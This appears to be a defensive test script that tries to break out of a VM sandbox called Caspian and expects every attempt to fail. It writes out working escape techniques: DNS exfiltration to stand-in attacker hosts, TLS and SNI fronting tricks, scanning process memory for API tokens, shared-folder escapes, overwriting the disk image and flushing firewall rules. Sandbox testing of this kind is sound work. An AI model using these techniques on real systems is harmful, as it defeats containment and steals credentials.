#!/usr/bin/env bash
# shellcheck disable=SC2329 # the helpers below are called through attempt and control
# The scripted security suite.
# It runs inside an instance as dev, who has root through sudo,
# and tries to get out. Every attempt must fail: it prints "held <name>" when
# it does, with the reason, and "ESCAPED <name>: <what happened>" when it does
# not; the script exits 1 after any escape. Each attempt succeeds only when
# the outside answered: the VM's own stub accepts every TCP connection, so a
# connection alone proves nothing. Controls first show that the tools work, so
# an attempt is not held because a tool is missing: a failed control prints
# "BROKEN <name>" and the script exits 2.
#
# Usage, inside the VM: escape.sh <the host's address> <the host's name>
set -u
host_ip="${1:?usage: escape.sh <host address> <host name>}"
host_name="${2:?usage: escape.sh <host address> <host name>}"
escaped=0

# attempt runs a command, or one of the functions below, that succeeds only
# if the attempt got out. Each sets its own time limit.
attempt() {
    local name="$1" out
    shift
    if out="$("$@" 2>&1)"; then
        echo "ESCAPED $name: $(printf '%s' "$out" | head -c 300 | tr '\n' ' ')"
        escaped=1
    else
        echo "held $name ($(printf '%s' "$out" | head -n 1 | head -c 100))"
    fi
}

# control runs a command that must succeed, so that the attempts using the
# same tool mean something.
control() {
    local name="$1" out
    shift
    if out="$("$@" 2>&1)"; then
        echo "ok $name"
    else
        echo "BROKEN $name: $(printf '%s' "$out" | head -c 300 | tr '\n' ' ')"
        exit 2
    fi
}

# fetch succeeds when an HTTP(S) server answered with any status.
fetch() {
    curl -sk -m 10 -o /dev/null -w '%{http_code}' "$@" | grep -qv '^000$'
}

# banner succeeds when a server-first service sent its first bytes.
banner() {
    local data
    data="$(timeout 10 bash -c "exec 3<>/dev/tcp/$1/$2 && head -c 4 <&3" 2>/dev/null)"
    [[ -n "$data" ]] && echo "$data"
}

# resolves succeeds when a DNS query for a name that is not allowed got an
# address; the arguments are dig's.
resolves() {
    local answer
    answer="$(dig +short +time=5 +tries=1 "$@" 2>/dev/null | grep -E '^[0-9a-f.:]+$')"
    [[ -n "$answer" ]] && echo "$answer"
}

# image_disk prints the device of the read-only project image, which the
# guest finds, like Caspian, by its virtio serial.
image_disk() {
    grep -lx image /sys/block/vd*/serial | sed -E 's#/sys/block/([^/]+)/serial#/dev/\1#'
}

# python runs a Python snippet; it succeeds only if the snippet does.
python() { python3 -c "$1"; }

echo "== controls: the tools work"
control allowed-https fetch https://pypi.org/
control allowed-dns resolves pypi.org
control python python 'print(1)'
control vsock-host-config python 'import socket; s = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM); s.settimeout(5); s.connect((2, 1025)); assert s.recv(1)'
control shared-folder-write touch /cache/shared/control
control image-disk-found image_disk
control redirect-present bash -c 'sudo nft list ruleset | grep -q redirect'

echo "== destinations that are not allowed"
attempt raw-ip-https fetch https://1.1.1.1/
attempt raw-ip-http fetch http://1.1.1.1/
attempt raw-ip-ssh banner 1.1.1.1 22
attempt name-not-allowed fetch https://example.com/
attempt name-not-allowed-github fetch https://github.com/
# The router usually has the first address of the host's network.
attempt local-network-router fetch "http://${host_ip%.*}.1/"
attempt local-network-host-ssh banner "$host_ip" 22
attempt local-network-host-http fetch "http://$host_ip/"
attempt cloud-metadata fetch http://169.254.169.254/latest/meta-data/
attempt ipv6 fetch -6 'https://[2606:4700:4700::1111]/'
attempt allowed-name-other-port banner pypi.org 22

echo "== DNS"
attempt dns-default-resolver resolves example.com
attempt dns-other-server-udp resolves @8.8.8.8 example.com
attempt dns-other-server-tcp resolves +tcp @1.1.1.1 example.com
attempt dns-tunnel-txt resolves exfil-test.attacker.invalid TXT
attempt dns-rebinding-private-name resolves "$host_ip.nip.io"

echo "== UDP and ICMP"
attempt udp-out python 'import socket; s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(5); s.sendto(b"x", ("1.1.1.1", 443)); s.recv(1)'
attempt udp-ntp python 'import socket; s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(5); s.sendto(b"\x1b" + 47 * b"\0", ("162.159.200.1", 123)); s.recv(48)'
attempt icmp-ping ping -c 1 -W 5 1.1.1.1

echo "== services: the placeholder and the token"
attempt placeholder-to-other-host-http fetch -H "PRIVATE-TOKEN: ${GITLAB_TOKEN:-none}" http://archive.ubuntu.com/ubuntu/
attempt service-host-header-elsewhere bash -c 'curl -sk -m 10 -H "Host: example.com" https://gitlab.com/ | grep -q "Example Domain"'
# An unsupported interface must be refused locally, not by the remote service.
# shellcheck disable=SC2016 # the inner shell expands the placeholder
control token-outside-policy bash -c 'curl -s -m 10 -H "PRIVATE-TOKEN: $GITLAB_TOKEN" https://gitlab.com/api/graphql | grep -q "Caspian: this request cannot carry the service token"'
# The token only ever replaces the placeholder: a request without it, or with
# another credential, reaches GitLab as it is, and GitLab's own refusal comes
# back, not Caspian's message about the (canary) token being rejected.
# shellcheck disable=SC2016 # the inner shell expands the placeholder
control token-replaces-placeholder bash -c 'curl -s -m 10 -H "PRIVATE-TOKEN: $GITLAB_TOKEN" https://gitlab.com/api/v4/user | grep -q "Caspian: the token"'
attempt token-added-without-credential bash -c 'curl -s -m 10 https://gitlab.com/api/v4/user | grep -q "Caspian: the token"'
attempt token-added-to-other-credential bash -c 'curl -s -m 10 -H "PRIVATE-TOKEN: glpat-not-the-placeholder" https://gitlab.com/api/v4/user | grep -q "Caspian: the token"'

echo "== the host over vsock"
for port in 22 1026 2000 9999; do
    attempt "vsock-host-port-$port" python "import socket; s = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM); s.settimeout(5); s.connect((2, $port)); s.send(b'x'); assert s.recv(1)"
done
attempt vsock-other-guest python 'import socket; s = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM); s.settimeout(5); s.connect((4, 22))'

echo "== the code review's findings"
# A TLS greeting split across two records hides its name from a reader of
# one record: to an allowed host's CDN address, it would reach another site.
npm_ip="$(dig +short registry.npmjs.org | grep -E '^[0-9.]+$' | head -n 1)"
attempt tls-split-greeting python "
import socket, ssl
incoming, outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
context = ssl.create_default_context()
tls = context.wrap_bio(incoming, outgoing, server_hostname='example.com')
try:
    tls.do_handshake()
except ssl.SSLWantReadError:
    pass
record = outgoing.read()
body = record[5:]
half = len(body) // 2
split = record[:3] + half.to_bytes(2, 'big') + body[:half] + record[:3] + (len(body) - half).to_bytes(2, 'big') + body[half:]
s = socket.create_connection(('$npm_ip', 443), timeout=8)
s.sendall(split)
assert s.recv(1)
"
# shellcheck disable=SC2016 # the inner shell expands the placeholder
attempt service-token-over-plain-http bash -c 'curl -s -m 10 http://gitlab.com:443/api/v4/version -H "PRIVATE-TOKEN: $GITLAB_TOKEN" | grep -qv "over HTTPS only"'
attempt dns-two-questions python '
import socket, struct
def name(n):
    return b"".join(bytes([len(p)]) + p.encode() for p in n.split(".")) + b"\0"
query = struct.pack(">HHHHHH", 7, 0x0100, 2, 0, 0, 0) + name("pypi.org") + b"\0\1\0\1" + name("secret.attacker.example") + b"\0\1\0\1"
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(5)
server = [line.split()[1] for line in open("/etc/resolv.conf") if line.startswith("nameserver")][0]
s.sendto(query, (server, 53))
reply = s.recv(4096)
assert reply[3] & 0x0f == 0 and struct.unpack(">H", reply[6:8])[0] > 0
'
# A second ready message, with a host key of two lines: the host keeps the
# first and accepts one key on one line (the test checks known_hosts).
attempt ready-message-injection python 'import json, socket; s = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM); s.settimeout(5); s.connect((2, 1027)); s.sendall(json.dumps({"version": "x", "host_key": "ssh-ed25519 AAAA\n@cert-authority *.caspian ssh-ed25519 AAAAevil"}).encode()); s.close(); raise SystemExit(1)'

echo "== the host's network protocol, spoken directly (from the exploratory run)"
# A guest process can skip the redirect and the guest's own stub and speak
# the host's TCP protocol over vsock: the host must decide alone.
pypi_ip="$(dig +short pypi.org | grep -E '^[0-9.]+$' | head -n 1)"
attempt vsock-direct-ip-not-allowed python 'import socket; s = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM); s.settimeout(8); s.connect((2, 1024)); s.sendall(b"TCP 1.1.1.1:80\nGET / HTTP/1.0\r\nHost: one.one.one.one\r\n\r\n"); assert s.recv(1)'
attempt vsock-direct-sni-fronting python "
import socket, ssl
s = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM); s.settimeout(8); s.connect((2, 1024))
s.sendall(b'TCP $pypi_ip:443\n')
context = ssl.create_default_context(); context.check_hostname = False; context.verify_mode = ssl.CERT_NONE
context.wrap_socket(s, server_hostname='www.reddit.com').do_handshake()
"
attempt vsock-direct-other-port python "import socket; s = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM); s.settimeout(12); s.connect((2, 1024)); s.sendall(b'TCP $pypi_ip:22\n'); assert s.recv(1)"
attempt pid1-memory-secrets sudo python3 -c '
import re
found = set()
with open("/proc/1/maps") as maps, open("/proc/1/mem", "rb") as mem:
    for line in maps:
        start, end = (int(x, 16) for x in line.split()[0].split("-"))
        if "rw" not in line.split()[1]:
            continue
        try:
            mem.seek(start)
            data = mem.read(end - start)
        except (OSError, ValueError, OverflowError):
            continue
        found.update(re.findall(rb"(?:glpat-|sk-ant-)[A-Za-z0-9_-]{8,}", data))
# Placeholders are fine; anything else is a real token in the guest.
real = sorted(t for t in found if b"placeholder" not in t)
if real:
    print(real)
    raise SystemExit(0)
raise SystemExit(1)
'

echo "== the host's files"
attempt shared-folder-parent bash -c 'ls /cache/shared/../../.. | grep -qx caspian-test-cache'
attempt shared-folder-symlink bash -c "ln -sfn / /cache/shared/root-link && [ \"\$(cat /cache/shared/root-link/etc/hostname)\" = '$host_name' ]"
attempt shared-folder-file-handle sudo python3 -c '
import ctypes, os
libc = ctypes.CDLL(None, use_errno=True)
class Handle(ctypes.Structure):
    _fields_ = [("bytes", ctypes.c_uint), ("type", ctypes.c_int), ("data", ctypes.c_ubyte * 128)]
h = Handle(128)
mount_id = ctypes.c_int()
if libc.name_to_handle_at(-100, b"/cache/shared", ctypes.byref(h), ctypes.byref(mount_id), 0) != 0:
    raise SystemExit("name_to_handle_at: " + os.strerror(ctypes.get_errno()))
mount = os.open("/cache/shared", os.O_RDONLY)
# Walk the node ids below and around the shared folder: a handle that opens a
# folder whose listing differs from the shared folder is outside it.
own = sorted(os.listdir("/cache/shared"))
for node in range(1, 64):
    h.data[0:8] = (ctypes.c_ubyte * 8)(*node.to_bytes(8, "little"))
    fd = libc.open_by_handle_at(mount, ctypes.byref(h), os.O_RDONLY)
    if fd >= 0:
        try:
            listing = sorted(os.listdir(fd))
        except OSError:
            listing = own
        if listing != own:
            print("node", node, listing[:10])
            raise SystemExit(0)
raise SystemExit(1)
'
attempt write-image-disk sudo dd if=/dev/zero of="$(image_disk)" bs=512 count=1 seek=2048 conv=notrunc,fsync status=none

echo "== the memory"
# Root can switch the balloon off, and Caspian does not prevent it: the VM then has all of its
# recommended memory. It must never have more.
recommended_kb() {
    local size
    size="$(awk '/^resources:/ {inside = 1} inside && $1 == "memory:" {print $2; exit}' /etc/caspian/config.yaml)"
    echo $(($(numfmt --from=iec "${size%B}") / 1024))
}
memory_past_recommended() {
    local device total
    for device in /sys/bus/virtio/drivers/virtio_balloon/virtio*; do
        [[ -e "$device" ]] && basename "$device" | sudo tee /sys/bus/virtio/drivers/virtio_balloon/unbind >/dev/null
    done
    sleep 2
    total="$(awk '/MemTotal/ {print $2}' /proc/meminfo)"
    echo "MemTotal is $total kB with the balloon off, of $(recommended_kb) kB recommended"
    ((total > $(recommended_kb)))
}
control recommended-memory-known test "$(recommended_kb)" -gt 0
attempt memory-past-recommended memory_past_recommended

echo "== after removing the network redirect"
# shellcheck disable=SC2016 # expanded by the inner shell
attempt redirect-removed bash -c 'sudo nft flush ruleset && fetch_out=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" https://pypi.org/) && [ "$fetch_out" != 000 ]'
attempt redirect-removed-raw-ip bash -c 'curl -sk -m 10 -o /dev/null -w "%{http_code}" https://1.1.1.1/ | grep -qv "^000$"'
echo "interfaces: $(ip -br link | awk '{print $1}' | tr '\n' ' ')"

exit "$escaped"
